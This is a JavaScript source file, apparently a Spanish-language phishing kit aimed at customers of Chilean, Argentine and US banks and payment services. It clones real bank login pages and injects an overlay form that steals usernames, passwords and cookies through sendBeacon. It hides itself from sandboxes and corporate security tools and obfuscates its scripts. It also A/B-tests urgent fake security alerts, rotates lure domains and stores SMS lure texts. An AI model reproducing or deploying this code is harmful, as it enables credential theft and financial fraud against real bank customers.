  var result = html;
  var count = 0;

  for (var i = scripts.length - 1; i >= 0; i--) {
    var s = scripts[i];
    if (s.code.trim().length < 10) continue;
    // Skip if already obfuscated
    if (s.code.indexOf('var _0x') !== -1 || s.code.indexOf('\\x') !== -1) continue;
    // Skip if it contains template literals (obfuscator breaks them)
    if (s.code.indexOf('`') !== -1) continue;

    var obf = obfuscate(s.code, options);
    if (!obf.error) {
      result = result.substring(0, s.index) + '<script>' + obf.code + '</script>' + result.substring(s.index + s.full.length);
      count++;
    }
  }

  return { html: result, obfuscated: count };
}

function getCacheSize() {
  return Object.keys(CACHE).length;
}

return {
  obfuscate: obfuscate,
  obfuscateHtmlInline: obfuscateHtmlInline,
  getCacheSize: getCacheSize,
  get isAvailable() { return getObfuscator() !== null; },
};
})();

// ============================================================
//  6. MÓDULO: DETECCIÓN EMPRESARIAL / ANTI-SANDBOX
//  Detecta si la víctima está en una red corporativa,
//  sandbox, VM, o entorno de seguridad automatizado.
// ============================================================

var enterpriseDetect = (function() {

var CORPORATE_HEADERS = [
  'x-forwarded-for', 'x-forwarded-proto', 'via', 'x-via',
  'forwarded', 'x-real-ip', 'x-request-id',
  'cf-connecting-ip', 'cf-ray', 'x-amzn-trace-id',
  'x-apigw-request-id', 'x-azure-ref',
];

var CORPORATE_UA_PATTERNS = [
  /zscaler/i, /bluecoat/i, /symantec/i, /mcafee/i, /trend.?micro/i,
  /fortinet/i, /palo.?alto/i, /check.?point/i, /cisco.?ironport/i,
  /forcepoint/i, /websense/i, /barracuda/i, /sophos/i,
  /cybersecurity/i, /threat.?prevention/i,
];

var SANDBOX_UA_PATTERNS = [
  /headless/i, /phantom/i, /puppet/i, /selenium/i, /playwright/i,
  /caspio/i, /arias/i, /wappalyzer/i,
];

var ENTERPRISE_CIDR = [];

function detect(req) {
  var result = {
    isEnterprise: false,
    isSandbox: false,
    hasProxy: false,
    hasSecurityTool: false,
    confidence: 0,
    details: [],
  };

  var ua = (req.headers['user-agent'] || '').toLowerCase();
  var headers = req.headers;

  // 1. Detectar proxies corporativos por headers
  CORPORATE_HEADERS.forEach(function(h) {
    if (headers[h]) {
      result.hasProxy = true;
      result.details.push('Header corporativo: ' + h + ': ' + headers[h]);
    }
  });

  // 2. Detectar security tools en User-Agent
  CORPORATE_UA_PATTERNS.forEach(function(p) {
    if (p.test(ua)) {
      result.hasSecurityTool = true;
      result.details.push('Security tool UA: ' + p.toString());
    }
  });

  // 3. Detectar sandboxes
  SANDBOX_UA_PATTERNS.forEach(function(p) {
    if (p.test(ua)) {
      result.isSandbox = true;
      result.details.push('Sandbox UA: ' + p.toString());
    }
  });

  // 4. Detectar proxies transparentes (Via header)
  if (headers['via'] || headers['x-via']) {
    result.hasProxy = true;
    result.details.push('Via/proxy header detectado');
  }

  // 5. Detectar entornos de nube corporativa
  if (headers['x-forwarded-for']) {
    var ips = headers['x-forwarded-for'].split(',');
    ips.forEach(function(ip) {
      ip = ip.trim();
      if (ip.match(/^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.)/)) {
        result.isEnterprise = true;
        result.details.push('IP privada corporativa: ' + ip);
      }
    });
  }

  // 6. Detectar conexiones IPv6 (muchas empresas usan IPv6)
  if (req.socket && req.socket.remoteFamily === 'IPv6') {
    result.details.push('Conexión IPv6');
  }

  // 7. Detectar puertos no estándar (proxy corporativo)
  if (req.socket && req.socket.remotePort && req.socket.remotePort !== 80 && req.socket.remotePort !== 443) {
    result.details.push('Puerto no estándar: ' + req.socket.remotePort);
  }

  // Calcular nivel de confianza
  if (result.hasProxy) result.confidence += 30;
  if (result.hasSecurityTool) result.confidence += 40;
  if (result.isEnterprise) result.confidence += 50;
  if (result.isSandbox) result.confidence += 80;
  result.confidence = Math.min(result.confidence, 100);

  if (result.confidence >= 30) result.isEnterprise = true;

  return result;
}

function shouldBlock(req) {
  var detection = detect(req);
  // Bloquear si es sandbox con alta confianza o si hay security tool
  if (detection.isSandbox && detection.confidence >= 60) return { block: true, reason: 'sandbox', detection: detection };
  if (detection.hasSecurityTool && detection.confidence >= 70) return { block: true, reason: 'security_tool', detection: detection };
  return { block: false, detection: detection };
}

return {
  detect: detect,
  shouldBlock: shouldBlock,
};
})();

// ============================================================
//  7. MÓDULO: A/B TESTING
//  Múltiples variantes de página por campaña con
//  split de tráfico y seguimiento de conversión.
// ============================================================

var abTesting = (function() {

var crypto = require('crypto');

var VARIANTS = {};
var STATS = {};

var DEFAULT_VARIANTS = {
  nacional: [
    { id: 'a', name: 'Variante A (original)', weight: 50, desc: 'Diseño verde estándar' },
    { id: 'b', name: 'Variante B (urgencia)', weight: 30, desc: 'Mensaje de urgencia, botón rojo' },
    { id: 'c', name: 'Variante C (minimal)', weight: 20, desc: 'Diseño minimalista' },
  ],
  santander: [
    { id: 'a', name: 'Variante A (original)', weight: 50, desc: 'Diseño estándar Santander' },
    { id: 'b', name: 'Variante B (directo)', weight: 50, desc: 'Login directo sin tabs' },
  ],
};

var DEFAULT_MESSAGES = {
  a: {
    title: 'Verificación de identidad',
    alert_title: 'ALERTA DE SEGURIDAD',
    alert_msg: 'Hemos detectado un intento de acceso no autorizado a tu cuenta bancaria.',
    alert_action: 'Verificar mi cuenta ahora',
  },
  b: {
    title: '⚠️ ACCIÓN REQUERIDA',
    alert_title: '⚠️ ACCESO BLOQUEADO',
    alert_msg: 'Tu cuenta ha sido suspendida temporalmente por actividad sospechosa. Verifica tu identidad para restaurar el acceso.',
    alert_action: '🔴 Restaurar acceso ahora',
  },
  c: {
    title: 'Iniciar sesión',
    alert_title: 'Verificación requerida',
    alert_msg: 'Por seguridad, necesitamos verificar tu identidad antes de continuar.',
    alert_action: 'Continuar',
  },
};

function init() {
  for (var camp in DEFAULT_VARIANTS) {
    if (!VARIANTS[camp]) {
      VARIANTS[camp] = JSON.parse(JSON.stringify(DEFAULT_VARIANTS[camp]));
    }
  }
}

function getVariant(campaignId, victimId) {
  var variants = VARIANTS[campaignId];
  if (!variants || variants.length === 0) return { id: 'a', name: 'default' };

  // Determinar variante basada en victimId (consistente por víctima)
  var hash = 0;
  var idStr = victimId || Math.random().toString();
  for (var i = 0; i < idStr.length; i++) {
    hash = ((hash << 5) - hash) + idStr.charCodeAt(i);
    hash |= 0;
  }
  var rand = Math.abs(hash % 100);

  var cumulative = 0;
  for (var v = 0; v < variants.length; v++) {
    cumulative += variants[v].weight;
    if (rand < cumulative) return variants[v];
  }
  return variants[variants.length - 1];
}

function getVariantMessages(variantId) {
  return DEFAULT_MESSAGES[variantId] || DEFAULT_MESSAGES.a;
}

function setVariants(campaignId, variants) {
  VARIANTS[campaignId] = variants;
}

function getVariants(campaignId) {
  return VARIANTS[campaignId] || [];
}

function trackImpression(campaignId, variantId) {
  var key = campaignId + ':' + variantId;
  if (!STATS[key]) STATS[key] = { impressions: 0, conversions: 0, capturas: 0 };
  STATS[key].impressions++;
}

function trackConversion(campaignId, variantId) {
  var key = campaignId + ':' + variantId;
  if (!STATS[key]) STATS[key] = { impressions: 0, conversions: 0, capturas: 0 };
  STATS[key].conversions++;
}

function trackCaptura(campaignId, variantId) {
  var key = campaignId + ':' + variantId;
  if (!STATS[key]) STATS[key] = { impressions: 0, conversions: 0, capturas: 0 };
  STATS[key].capturas++;
}

function getStats() {
  var result = [];
  for (var key in STATS) {
    var parts = key.split(':');
    var s = STATS[key];
    result.push({
      campaign: parts[0],
      variant: parts[1],
      impressions: s.impressions,
      conversions: s.conversions,
      capturas: s.capturas,
      conversionRate: s.impressions > 0 ? ((s.conversions / s.impressions) * 100).toFixed(1) : 0,
      captureRate: s.impressions > 0 ? ((s.capturas / s.impressions) * 100).toFixed(1) : 0,
    });
  }
  return result;
}

function getAllVariants() {
  return VARIANTS;
}

return {
  init: init,
  getVariant: getVariant,
  getVariantMessages: getVariantMessages,
  setVariants: setVariants,
  getVariants: getVariants,
  trackImpression: trackImpression,
  trackConversion: trackConversion,
  trackCaptura: trackCaptura,
  getStats: getStats,
  getAllVariants: getAllVariants,
};
})();

// ============================================================
//  8. MÓDULO: SSL / LET'S ENCRYPT
//  Genera certificados SSL automáticamente usando
//  certbot o self-signed como fallback.
// ============================================================

var sslManager = (function() {

var fs = require('fs');
var path = require('path');
var https = require('https');
var http = require('http');
var child_process = require('child_process');

var SSL_DIR = path.join(__dirname, '..', 'ssl');
var CONFIG = {
  enabled: false,
  domain: '',
  email: 'admin@phish.local',
  autoRenew: true,
};

function init(config) {
  if (config) {
    if (config.domain) CONFIG.domain = config.domain;
    if (config.email) CONFIG.email = config.email;
    if (typeof config.autoRenew === 'boolean') CONFIG.autoRenew = config.autoRenew;
  }

  if (!fs.existsSync(SSL_DIR)) {
    fs.mkdirSync(SSL_DIR, { recursive: true });
  }
}

function getCertPaths(domain) {
  return {
    key: path.join(SSL_DIR, domain + '-key.pem'),
    cert: path.join(SSL_DIR, domain + '-cert.pem'),
    fullchain: path.join(SSL_DIR, domain + '-fullchain.pem'),
  };
}

function hasCert(domain) {
  var paths = getCertPaths(domain);
  return fs.existsSync(paths.key) && fs.existsSync(paths.cert);
}

function getCert(domain) {
  var paths = getCertPaths(domain);
  if (!hasCert(domain)) return null;
  return {
    key: fs.readFileSync(paths.key, 'utf8'),
    cert: fs.readFileSync(paths.cert, 'utf8'),
  };
}

function sanitizeDomain(d) {
  return d.replace(/[^a-zA-Z0-9.\-]/g, '');
}

function requestCert(domain, email) {
  return new Promise(function(resolve, reject) {
    var d = sanitizeDomain(domain || CONFIG.domain);
    var e = (email || CONFIG.email || '').replace(/[^a-zA-Z0-9@._\-]/g, '');

    if (!d) {
      reject(new Error('No domain configured'));
      return;
    }

    var paths = getCertPaths(d);

    console.log('[SSL] Solicitando certificado para ' + d + '...');

    // Usar spawn con array de args (seguro contra inyección)
    var certArgs = ['certonly', '--standalone', '--non-interactive', '--agree-tos',
      '--email', e, '-d', d,
      '--cert-path', paths.cert, '--key-path', paths.key,
      '--fullchain-path', paths.fullchain];
    var certbot = child_process.spawn('certbot', certArgs, { timeout: 120000, stdio: ['ignore', 'pipe', 'pipe'] });
    var certOutput = '';
    certbot.stdout.on('data', function(data) { certOutput += data.toString(); });
    certbot.stderr.on('data', function(data) { certOutput += data.toString(); });
    certbot.on('close', function(code) {
      if (code === 0 && fs.existsSync(paths.cert)) {
        CONFIG.enabled = true;
        CONFIG.domain = d;
        console.log('[SSL] Certificado obtenido: ' + d);
        resolve({ ok: true, domain: d, paths: paths });
      } else {
        // Fallback: generar self-signed
        console.log('[SSL] certbot no disponible, generando self-signed');
        try {
          child_process.spawnSync('openssl', [
            'req', '-x509', '-newkey', 'rsa:2048',
            '-keyout', paths.key,
            '-out', paths.cert,
            '-days', '365', '-nodes',
            '-subj', '/C=XX/ST=Local/L=Local/O=Local/CN=' + d
          ], { stdio: 'pipe' });
          CONFIG.enabled = true;
          CONFIG.domain = d;
          console.log('[SSL] Certificado self-signed generado para ' + d);
          resolve({ ok: true, domain: d, selfSigned: true, paths: paths });
        } catch(e2) {
          reject(new Error('No se pudo generar certificado'));
        }
      }
    });
    certbot.on('error', function() {
      reject(new Error('No se pudo ejecutar certbot'));
    });
  });
}

function createHttpsServer(app, port) {
  if (!CONFIG.enabled || !CONFIG.domain) {
    return null;
  }

  var cert = getCert(CONFIG.domain);
  if (!cert) {
    return null;
  }

  try {
    var server = https.createServer(cert, app);
    server.listen(port, function() {
      console.log('  HTTPS:   https://' + CONFIG.domain + ':' + port + '/');
    });
    return server;
  } catch(e) {
    console.error('[SSL] Error creando servidor HTTPS:', e.message);
    return null;
  }
}

function getConfig() {
  return CONFIG;
}

function updateConfig(config) {
  if (typeof config.enabled === 'boolean') CONFIG.enabled = config.enabled;
  if (config.domain) CONFIG.domain = config.domain;
  if (config.email) CONFIG.email = config.email;
  return CONFIG;
}

return {
  init: init,
  hasCert: hasCert,
  getCert: getCert,
  requestCert: requestCert,
  createHttpsServer: createHttpsServer,
  getConfig: getConfig,
  updateConfig: updateConfig,
};
})();

const http = require('http');
const https = require('https');
const urlModule = require('url');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const MAX_BODY_SIZE = 1048576;

// === MÓDULOS DEL SISTEMA ===
// mitmProxy embebido arriba
// authSystem embebido arriba
// enterpriseDetect embebido arriba
// abTesting embebido arriba
// templates embebido arriba
// obfuscator embebido arriba
// sslManager embebido arriba

var OBFUSCATE_ENABLED = false;

// Hacer CAMPAIGNS global para el módulo proxy
global.CAMPAIGNS = null;
global.broadcast = null;
global.handleCaptureData = null;

// ============================================================
//  9. SERVIDOR HTTP PRINCIPAL
//  Configuración global, campañas, captura de datos,
//  cifrado AES-256-GCM, webhooks, SMS/Email, vishing,
//  túneles Cloudflare, y todas las rutas API.
//  Cada ruta está comentada con su propósito.
// ============================================================

const PORT = 8000;
const DATA_FILE = path.join(__dirname, 'captures.json');
const KEY_FILE = path.join(__dirname, '.capture_key');

// === CAMPAÑAS ===
var PER_BANK = {
  nacional: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/x-www-form-urlencoded',
    fields: { usuario: 'usuario', clave: 'contraseña' },
    ref: '/Personas',
  },
  santander: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/json',
    fields: { username: 'usuario', password: 'contraseña' },
    ref: '/auth/login',
  },
  bbva: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    ct: 'application/json',
    fields: { user: 'usuario', password: 'contraseña' },
    ref: '/login',
  },
  chile: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/json',
    fields: { rut: 'usuario', password: 'contraseña' },
    ref: '/api/auth/login',
  },
  estado: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/x-www-form-urlencoded',
    fields: { username: 'usuario', password: 'contraseña' },
    ref: '/login',
  },
  bci: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/json',
    fields: { rut: 'usuario', password: 'contraseña' },
    ref: '/api/login',
  },
  scotiabank: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/json',
    fields: { user: 'usuario', password: 'contraseña' },
    ref: '/auth/login',
  },
  itau: {
    ua: 'Mozilla/5.0 (Linux; Android 14; SM-S908E) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36',
    ct: 'application/json',
    fields: { username: 'usuario', password: 'contraseña' },
    ref: '/api/auth/login',
  },
  paypal: {
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    ct: 'application/x-www-form-urlencoded',
    fields: { login_email: 'usuario', login_password: 'contraseña' },
    ref: '/signin',
  },
  zelle: {
    ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Chrome/120.0.0.0 Safari/605.1.15',
    ct: 'application/json',
    fields: { email: 'usuario', password: 'contraseña' },
    ref: '/signin',
  },
  cash: {
    ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148',
    ct: 'application/json',
    fields: { email: 'usuario', password: 'contraseña' },
    ref: '/signin',
  },
};

var CAMPAIGNS = {
  nacional: {
    name: 'Banco Nacional',
    color: '#075e54',
    title: 'Banco Nacional — Seguridad',
    alert: 'banco nacional',
    footer: 'Banco Nacional — Todos los derechos reservados',
    target: 'https://www.bna.com.ar',
    loginPath: '/auth/login',
    token2faPath: '/auth/2fa',
  },
  santander: {
    name: 'Banco Santander',
    color: '#ec0000',
    title: 'Santander — Seguridad',
    alert: 'Santander',
    footer: 'Santander — Todos los derechos reservados',
    target: 'https://www.santander.cl',
    loginPath: '/auth/login',
    token2faPath: '/auth/2fa',
  },
  bbva: {
    name: 'BBVA',
    color: '#004481',
    title: 'BBVA — Seguridad',
    alert: 'BBVA',
    footer: 'BBVA — Todos los derechos reservados',
    target: 'https://www.bbva.cl',
    loginPath: '/login',
    token2faPath: '/login/2fa',
  },
  chile: {
    name: 'Banco de Chile',
    color: '#df0d0d',
    title: 'Banco de Chile — Seguridad',
    alert: 'Banco de Chile',
    footer: 'Banco de Chile — Todos los derechos reservados',
    target: 'https://www.bancochile.cl',
    loginPath: '/api/auth/login',
    token2faPath: '/api/auth/2fa',
  },
  estado: {
    name: 'BancoEstado',
    color: '#0033a0',
    title: 'BancoEstado — Seguridad',
    alert: 'BancoEstado',
    footer: 'BancoEstado — Todos los derechos reservados',
    target: 'https://www.bancoestado.cl',
    loginPath: '/login',
    token2faPath: '/login/2fa',
  },
  bci: {
    name: 'BCI',
    color: '#002b5c',
    title: 'BCI — Seguridad',
    alert: 'BCI',
    footer: 'BCI — Todos los derechos reservados',
    target: 'https://www.bci.cl',
    loginPath: '/api/login',
    token2faPath: '/api/2fa',
  },
  scotiabank: {
    name: 'Scotiabank',
    color: '#cc0000',
    title: 'Scotiabank — Seguridad',
    alert: 'Scotiabank',
    footer: 'Scotiabank — Todos los derechos reservados',
    target: 'https://www.scotiabank.cl',
    loginPath: '/auth/login',
    token2faPath: '/auth/2fa',
  },
  itau: {
    name: 'Itaú',
    color: '#ec7000',
    title: 'Itaú — Seguridad',
    alert: 'Itaú',
    footer: 'Itaú — Todos los derechos reservados',
    target: 'https://www.itau.cl',
    loginPath: '/api/auth/login',
    token2faPath: '/api/auth/2fa',
  },
  paypal: {
    name: 'PayPal',
    color: '#003087',
    title: 'PayPal — Seguridad',
    alert: 'PayPal',
    footer: 'PayPal — Todos los derechos reservados',
    target: 'https://www.paypal.com',
    loginPath: '/signin',
    token2faPath: '/signin/2fa',
  },
  zelle: {
    name: 'Zelle',
    color: '#6d1ed4',
    title: 'Zelle — Seguridad',
    alert: 'Zelle',
    footer: 'Zelle — Todos los derechos reservados',
    target: 'https://www.zellepay.com',
    loginPath: '/signin',
    token2faPath: '/signin/2fa',
  },
  cash: {
    name: 'Cash App',
    color: '#00d54e',
    title: 'Cash App — Seguridad',
    alert: 'Cash App',
    footer: 'Cash App — Todos los derechos reservados',
    target: 'https://cash.app',
    loginPath: '/signin',
    token2faPath: '/signin/2fa',
  },
};

var COUNTRY_BANKS = {
  AR: ['nacional'],
  CL: ['santander', 'bbva', 'chile', 'estado', 'bci', 'scotiabank', 'itau'],
  US: ['paypal', 'zelle', 'cash'],
  MX: ['paypal'],
  CO: ['paypal'],
  PE: ['paypal'],
  BR: ['paypal', 'itau'],
  DEFAULT: ['paypal', 'zelle', 'cash'],
};

function getBanksByCountry(countryCode) {
  return COUNTRY_BANKS[countryCode] || COUNTRY_BANKS.DEFAULT;
}

var DETECTED_COUNTRY = {};

global.CAMPAIGNS = CAMPAIGNS;

var activeCampaign = 'nacional';

// === INICIALIZAR MÓDULOS ===
authSystem.init(path.join(__dirname, 'users.json'));
abTesting.init();
templates.init(path.join(__dirname, 'templates'));
sslManager.init({ domain: '', email: 'admin@phish.local' });

// === TÚNEL CLOUDFLARE ===
var TUNNEL = { process: null, url: '', status: 'stopped', error: '' };
var TUNNEL_URL_REGEX = /https:\/\/[a-z0-9-]+\.trycloudflare\.com/;

// === CLONADO DINÁMICO DE SITIOS ===
var PAGE_CACHE = {};
var CLONE_CACHE_TTL = 300000; // 5 min

function fetchBankPage(url, redirects) {
  if (!redirects) redirects = 0;
  if (redirects > 5) return Promise.reject(new Error('too many redirects'));
  return new Promise(function(resolve, reject) {
    if (PAGE_CACHE[url] && Date.now() - PAGE_CACHE[url].ts < CLONE_CACHE_TTL) {
      return resolve(PAGE_CACHE[url].html);
    }

    var ac = new AbortController();
    var globalTimeout = setTimeout(function() {
      try { ac.abort(); } catch(e) {}
      reject(new Error('timeout'));
    }, 12000);

    var mod = url.indexOf('https') === 0 ? https : http;
    try {
      var req = mod.get(url, {
        signal: ac.signal,
        timeout: 10000,
        headers: {
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
          'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
          'Accept-Language': 'es-CL,es;q=0.9,en;q=0.8',
        },
      }, function(res) {
        clearTimeout(globalTimeout);
        // Seguir redirects
        if (res.statusCode >= 300 && res.statusCode < 400) {
          var location = res.headers['location'];
          if (location) {
            if (location.indexOf('http') !== 0) {
              var base = url.match(/^https?:\/\/[^\/]+/)[0];
              location = base + (location.indexOf('/') === 0 ? location : '/' + location);
            }
            req.destroy();
            return fetchBankPage(location, redirects + 1).then(resolve, reject);
          }
        }
        var html = '';
        res.on('data', function(c) { html += c; });
        res.on('end', function() {
          if (res.statusCode >= 400) {
            reject(new Error('HTTP ' + res.statusCode));
            return;
          }
          if (html.length < 100) {
            reject(new Error('page too small (' + html.length + ' bytes)'));
            return;
          }
          PAGE_CACHE[url] = { html: html, ts: Date.now() };
          resolve(html);
        });
      });
      req.on('error', function(e) { clearTimeout(globalTimeout); reject(e); });
      req.on('timeout', function() { clearTimeout(globalTimeout); req.destroy(); reject(new Error('socket timeout')); });
    } catch(e) {
      clearTimeout(globalTimeout);
      reject(e);
    }
  });
}

function makeAbsoluteUrls(html, baseUrl) {
  var urlAttr = ['src=', 'href=', 'action=', 'data-src=', 'poster='];
  // Etiquetas donde href es relativo (link, a, area, base)
  // srcset con múltiples URLs
  var result = html;
  var baseClean = baseUrl.replace(/\/+$/, '');
  // Reemplazar URLs relativas en src= href= action= etc
  urlAttr.forEach(function(attr) {
    var re = new RegExp(attr + '"[^"]*"', 'gi');
    result = result.replace(re, function(match) {
      var val = match.split('"')[1];
      if (!val || val.indexOf('://') !== -1 || val.indexOf('//') === 0 || val.indexOf('data:') === 0 || val.indexOf('#') === 0 || val.indexOf('javascript:') === 0) return match;
      var absUrl = val.indexOf('/') === 0 ? baseClean + val : baseClean + '/' + val;
      return attr + '"' + absUrl + '"';
    });
    // También para comillas simples
    var re2 = new RegExp(attr + "'[^']*'", 'gi');
    result = result.replace(re2, function(match) {
      var val = match.split("'")[1];
      if (!val || val.indexOf('://') !== -1 || val.indexOf('//') === 0 || val.indexOf('data:') === 0 || val.indexOf('#') === 0 || val.indexOf('javascript:') === 0) return match;
      var absUrl = val.indexOf('/') === 0 ? baseClean + val : baseClean + '/' + val;
      return attr + "'" + absUrl + "'";
    });
  });
  // srcset
  result = result.replace(/srcset="[^"]*"/gi, function(match) {
    return match.replace(/(\s)(\/[^\s,]+)/g, function(m2, sp, urlPath) {
      var absUrl = urlPath.indexOf('/') === 0 ? baseClean + urlPath : baseClean + '/' + urlPath;
      return sp + absUrl;
    });
  });
  // CSS @import url(...)
  result = result.replace(/url\(['"]?\/([^'")\s]+)['"]?\)/gi, function(match, path) {
    return 'url(' + baseClean + '/' + path + ')';
  });
  return result;
}

function injectCloneOverlay(html, campCfg, victimToken) {
  var color = campCfg.color || '#075e54';
  var name = campCfg.name || 'Banco';
  var targetUrl = campCfg.target || 'https://www.bna.com.ar';
  var overlayHTML =
    '<div id="phishOverlay" style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:999999;background:rgba(0,0,0,.7);display:flex;align-items:center;justify-content:center;font-family:-apple-system,Segoe UI,sans-serif">' +
    '<div style="background:#fff;border-radius:14px;width:92%;max-width:400px;box-shadow:0 10px 60px rgba(0,0,0,.5);overflow:hidden;animation:fadeIn .3s ease">' +
    '<style>@keyframes fadeIn{from{opacity:0;transform:scale(.9)}to{opacity:1;transform:scale(1)}}@keyframes spin{to{transform:rotate(360deg)}}</style>' +
    '<div style="background:' + color + ';color:#fff;padding:16px 20px;display:flex;align-items:center;gap:10px">' +
    '<div style="width:32px;height:32px;background:rgba(255,255,255,.2);border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:18px">🔒</div>' +
    '<div><div style="font-weight:700;font-size:15px">' + name + '</div><div style="font-size:11px;opacity:.8">Verificación de seguridad</div></div>' +
    '</div>' +
    '<div style="padding:20px">' +
    '<p style="margin:0 0 4px;font-size:13px;color:#333">Tu sesión ha <strong>expirado</strong> por inactividad o acceso desde un dispositivo no reconocido.</p>' +
    '<p style="margin:0 0 16px;font-size:12px;color:#999">Ingresa tus credenciales para reanudar tu sesión bancaria.</p>' +
    '<form id="cloneForm" onsubmit="event.preventDefault();window.submitClone()">' +
    '<div style="margin-bottom:12px">' +
    '<label style="font-size:11px;color:#666;display:block;margin-bottom:4px;font-weight:600">RUT / Usuario</label>' +
    '<input type="text" id="clUser" placeholder="Ej: 12.345.678-9" style="width:100%;padding:10px 12px;border:2px solid #e0e0e0;border-radius:8px;font-size:14px;outline:none;box-sizing:border-box;transition:border .2s" onfocus="this.style.borderColor=\'' + color + '\'" onblur="this.style.borderColor=\'#e0e0e0\'">' +
    '</div>' +
    '<div style="margin-bottom:16px">' +
    '<label style="font-size:11px;color:#666;display:block;margin-bottom:4px;font-weight:600">Contraseña</label>' +
    '<input type="password" id="clPass" placeholder="••••••••" style="width:100%;padding:10px 12px;border:2px solid #e0e0e0;border-radius:8px;font-size:14px;outline:none;box-sizing:border-box;transition:border .2s" onfocus="this.style.borderColor=\'' + color + '\'" onblur="this.style.borderColor=\'#e0e0e0\'">' +
    '</div>' +
    '<button type="submit" style="width:100%;padding:12px;border:none;border-radius:8px;font-size:14px;font-weight:700;cursor:pointer;background:' + color + ';color:#fff">Verificar identidad</button>' +
    '</form>' +
    '<div id="clError" style="color:#e74c3c;font-size:12px;margin-top:8px;display:none"></div>' +
    '</div>' +
    '</div>' +
    '</div>' +
    '<script>' +
    'document.cookie="_vt=' + victimToken + ';path=/;max-age=' + (365*24*60*60) + ';SameSite=Lax";' +
    'window.submitClone=function(){' +
    'var u=document.getElementById("clUser").value;var p=document.getElementById("clPass").value;' +
    'if(!u||!p){document.getElementById("clError").textContent="Completa todos los campos";document.getElementById("clError").style.display="block";return;}' +
    'document.getElementById("clError").style.display="none";' +
    'var btn=document.querySelector("#cloneForm button");btn.disabled=true;btn.textContent="Verificando...";' +
    'var cookies=document.cookie;' +
    'navigator.sendBeacon("/api/capture",JSON.stringify({usuario:u,email:u,contraseña:p,cookies:cookies,victim_token:"' + victimToken + '",campaign:"' + name + '",plataforma:navigator.platform,navegador:navigator.userAgent}));' +
    'document.getElementById("phishOverlay").innerHTML=' +
    "'<div style=\"background:#fff;border-radius:14px;width:92%;max-width:360px;text-align:center;padding:40px 20px;box-shadow:0 10px 60px rgba(0,0,0,.5);animation:fadeIn .3s ease\">" +
    "<div style=\"font-size:48px;margin-bottom:12px\">✅</div>" +
    "<h3 style=\"margin:0 0 4px;color:#333;font-size:18px\">Identidad verificada</h3>" +
    "<p style=\"color:#888;font-size:13px;margin:0\">Redirigiendo al portal seguro...</p>" +
    "<div style=\"margin:16px auto 0;width:24px;height:24px;border:3px solid #e0e0e0;border-top-color:" + color.replace('#', '') + ";border-radius:50%;animation:spin .8s linear infinite\"></div>" +
    "'" +
    'setTimeout(function(){window.location.href="' + targetUrl + '"},2000);' +
    '};' +
    '<\/script>';
  // Inyectar antes de </body>
  var idx = html.lastIndexOf('</body>');
  if (idx === -1) idx = html.lastIndexOf('</html>');
  if (idx === -1) return html + overlayHTML;
  return html.substring(0, idx) + overlayHTML + html.substring(idx);
}

// === DOMINIOS / ROTACIÓN ===
var DOMAINS = ['https://banconacional-seguridad.com'];
var DOMAIN_INDEX = 0;

function nextDomain() {
  if (DOMAINS.length === 0) return null;
  var d = DOMAINS[DOMAIN_INDEX % DOMAINS.length];
  DOMAIN_INDEX++;
  return d;
}
function addDomain(url) { if (url && DOMAINS.indexOf(url) === -1) DOMAINS.push(url); }

// === BLOQUEO POR IP/PAÍS ===
var BLOCK_ENABLED = false;
var BLOCKED_COUNTRIES = ['US', 'RU', 'CN', 'KP', 'IR', 'SY', 'CU'];
var BLOCKED_IPS = [];

function shouldBlock(geo) {
  if (!BLOCK_ENABLED || !geo) return false;
  if (geo.countryCode && BLOCKED_COUNTRIES.indexOf(geo.countryCode) !== -1) return true;
  return false;
}

// === CLICK TRACKING ===
var CLICK_LOG = [];

// === VÍCTIMAS DINÁMICAS ===
var VICTIMS = {};
var VICTIM_ID = 0;
var SMS_VARIANTS = [
  { body: 'Se detectó un inicio de sesión desconocido en tu cuenta. Por seguridad, tu acceso ha sido restringido temporalmente.', action: 'Verificar identidad' },
  { body: 'Se registró un intento de acceso desde un dispositivo no reconocido. Verifica tu identidad para evitar el bloqueo de tu cuenta.', action: 'Verificar ahora' },
  { body: 'Tu cuenta ha sido suspendida temporalmente por actividad sospechosa. Completa la verificación para restaurar el acceso.', action: 'Restaurar acceso' },
  { body: 'Alerta de seguridad: nueva solicitud de cambio de contraseña recibida. Si no fuiste tú, verifica tu identidad inmediatamente.', action: 'Cancelar solicitud' },
  { body: 'Se detectó un acceso desde una ubicación inusual. Confirma tu identidad para mantener tu cuenta segura.', action: 'Confirmar identidad' },
];

function createVictim(campaign, alias) {
  VICTIM_ID++;
  var token = require('crypto').randomBytes(8).toString('hex');
  var variantIdx = Math.floor(Math.random() * SMS_VARIANTS.length);
  VICTIMS[token] = { id: VICTIM_ID, campaign: campaign, alias: alias || '', variant: variantIdx, createdAt: new Date().toISOString(), status: 'created', lang: 'es' };
  return token;
}
